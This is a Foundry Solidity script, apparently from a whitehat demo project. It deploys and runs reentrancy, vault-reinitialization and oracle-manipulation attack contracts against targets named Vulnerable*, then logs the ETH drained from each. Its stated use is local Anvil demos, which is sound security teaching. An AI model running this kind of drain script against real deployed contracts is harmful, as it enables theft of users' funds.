// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;

import { Script, console } from "forge-std/Script.sol";
import { AttackBank } from "src/attacks/AttackBank.sol";
import { AttackVault } from "src/attacks/AttackVault.sol";
import { AttackLending } from "src/attacks/AttackLending.sol";

/// @title ExecuteAttacks
/// @notice Deploys and runs whitehat attack contracts against registered targets.
///
/// Target addresses are passed as environment variables:
///   BANK_ADDRESS    — VulnerableBank address (reentrancy exploit)
///   VAULT_ADDRESS   — VulnerableVault address (reinitialize + sweep)
///   LENDING_ADDRESS — VulnerableLending address (price oracle manipulation)
///
/// Usage (local Anvil demo):
///   BANK_ADDRESS=0x... VAULT_ADDRESS=0x... LENDING_ADDRESS=0x... \
///   forge script script/ExecuteAttacks.s.sol \
///     --rpc-url http://localhost:8545 \
///     --broadcast --legacy
///
/// Or use: npm run demo:attack (handled by execute-attacks.ts)
contract ExecuteAttacks is Script {
    address constant ATTACK_REGISTRY = 0x9E62988ccA776ff6613Fa68D34c9AB5431Ce57e1;

    // Anvil account #0 — always funded, no setup required for local demos
    function run() external {
        address bankAddr    = vm.envOr("BANK_ADDRESS",    address(0));
        address vaultAddr   = vm.envOr("VAULT_ADDRESS",   address(0));
        address lendingAddr = vm.envOr("LENDING_ADDRESS", address(0));

        // Broadcaster set via --private-key on CLI (testnet) or ANVIL_KEY default (local).
        // For local Anvil: execute-attacks.ts passes PRIVATE_KEY=ANVIL_KEY in env,
        // and forge picks it up via --private-key in the command.
        vm.startBroadcast();

        console.log("");
        console.log("  Attack Execution");
        console.log("  AttackRegistry:", ATTACK_REGISTRY);
        console.log("");

        // ─── Attack 1: VulnerableBank (reentrancy) ────────────────────────────
        if (bankAddr != address(0)) {
            console.log("  [1/3] Attacking VulnerableBank:", bankAddr);
            uint256 bankBefore = bankAddr.balance;

            AttackBank attackBank = new AttackBank(ATTACK_REGISTRY);
            // Fund with enough to cover the dynamic seed (1/10 of bank balance + buffer)
            uint256 bankSeed = bankBefore / 10 + 1;
            (bool _ok1,) = payable(address(attackBank)).call{value: bankSeed}("");
            require(_ok1, "seed bank failed");
            attackBank.attack(bankAddr);

            uint256 drained = bankBefore - bankAddr.balance;
            console.log("        Drained:", drained / 1e15, "mETH");
        }

        // ─── Attack 2: VulnerableVault (reinitialize + tx.origin sweep) ──────
        if (vaultAddr != address(0)) {
            console.log("  [2/3] Attacking VulnerableVault:", vaultAddr);
            uint256 vaultBefore = vaultAddr.balance;

            AttackVault attackVault = new AttackVault(ATTACK_REGISTRY);
            attackVault.attack(vaultAddr);

            uint256 drained = vaultBefore - vaultAddr.balance;
            console.log("        Drained:", drained / 1e15, "mETH");
        }

        // ─── Attack 3: VulnerableLending (price oracle manipulation) ─────────
        if (lendingAddr != address(0)) {
            console.log("  [3/3] Attacking VulnerableLending:", lendingAddr);
            uint256 lendingBefore = lendingAddr.balance;

            AttackLending attackLending = new AttackLending(ATTACK_REGISTRY);
            // 1 wei needed for the collateral deposit
            (bool _ok2,) = payable(address(attackLending)).call{value: 1}("");
            require(_ok2, "seed lending failed");
            attackLending.attack(lendingAddr);

            uint256 drained = lendingBefore - lendingAddr.balance;
            console.log("        Drained:", drained / 1e15, "mETH");
        }

        console.log("");
        console.log("  Attacks complete. Funds distributed to recovery address.");
        console.log("");

        vm.stopBroadcast();
    }
}
